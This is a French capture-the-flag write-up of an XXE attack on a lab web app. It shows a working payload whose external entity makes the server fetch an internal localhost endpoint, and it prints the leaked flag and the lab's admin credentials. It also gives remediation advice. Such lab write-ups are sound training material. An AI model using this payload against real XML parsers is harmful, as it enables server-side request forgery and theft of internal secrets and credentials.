# Cheminement — XXE (on fait lire au serveur son fichier interne)

## 1. La page /staff avoue que le parser XML est vulnérable
Sur `/staff`, l'encadré **"Platform status"** affiche l'état de la plateforme, dont :

    XML parser: stdlib ET (unsafe)

Rien que cette ligne nous dit que le serveur est vulnérable à la **XXE**. On cherche donc
un endroit où il parse du XML qu'on lui donne.

## 2. La page /agenda confirme le format attendu (juste sous l'upload)
Sur `/agenda`, le formulaire **"Import XML agenda"** (`POST /agenda/import`, champ `file`,
`accept=".xml"`) est **juste au-dessus** d'un encadré **"Expected format"** qui donne le
modèle exact à respecter :

    <?xml version="1.0"?>
    <agenda>
      <event>
        <title>Piscine day 1</title>
        <date>2042-01-15</date>
      </event>
    </agenda>

→ Donc pas besoin de deviner les balises : l'appli documente elle-même sa structure.

Juste en dessous, une phrase finit de nous mettre sur la voie :

    External entities are supported for advanced calendar integrations.

Autrement dit : les **entités externes sont acceptées**. Présenté comme une "fonctionnalité",
c'est en réalité le feu vert pour la XXE.

## 3. On reprend la structure donnée et on ajoute une entité externe
On repart du XML exact de l'encadré "Expected format", et on ajoute en haut un `DOCTYPE`
qui déclare une **entité externe** `xxe`. Cette entité interroge le serveur sur un endpoint
interne repéré dans un commentaire HTML de `/staff` :

    <!-- NOTE: /internal/config restricted to localhost only. do not expose. -->

Cet endpoint n'est censé être accessible QUE depuis le serveur lui-même (localhost). Mais
via la XXE, c'est **le serveur** qui va faire la requête à notre place. Le payload (evil.xml) :

    <?xml version="1.0"?>
    <!DOCTYPE agenda [
      <!ENTITY xxe SYSTEM "http://localhost:4942/internal/config">
    ]>
    <agenda>
      <event>
        <title>Piscine day 1</title>
        <date>&xxe;</date>
      </event>
    </agenda>

`&xxe;` est placé dans un champ réfléchi : à l'affichage, il est remplacé par le contenu
de `/internal/config`. (Détail : `file://` est ignoré par ce parser, seul `http://` marche.)

## 4. On récupère le flag
On envoie evil.xml via le formulaire.
Le contenu de `/internal/config` est dans la réponse a la requete. On le lit dans l'inspecteur
→ onglet **Réseau** → requête `POST import` → **Réponse** (HTML). On y trouve :

- le flag : `FLAG{d3fus3dxml_n3xt_spr1nt_pr0m1s3}`
- le login + mot de passe admin **PocketBase** : `admin@42network.local` / `Darkly42Admin!`

## Impact
Lecture de fichiers/endpoints internes du serveur (SSRF) : ici, fuite du secret JWT et des
identifiants admin PocketBase → accès total à la base de données.

## Remédiation
- Utiliser un parser durci (`defusedxml`) ou **désactiver les entités externes / le DOCTYPE**.
- Ne pas exposer d'endpoint interne sensible comme `/internal/config`.
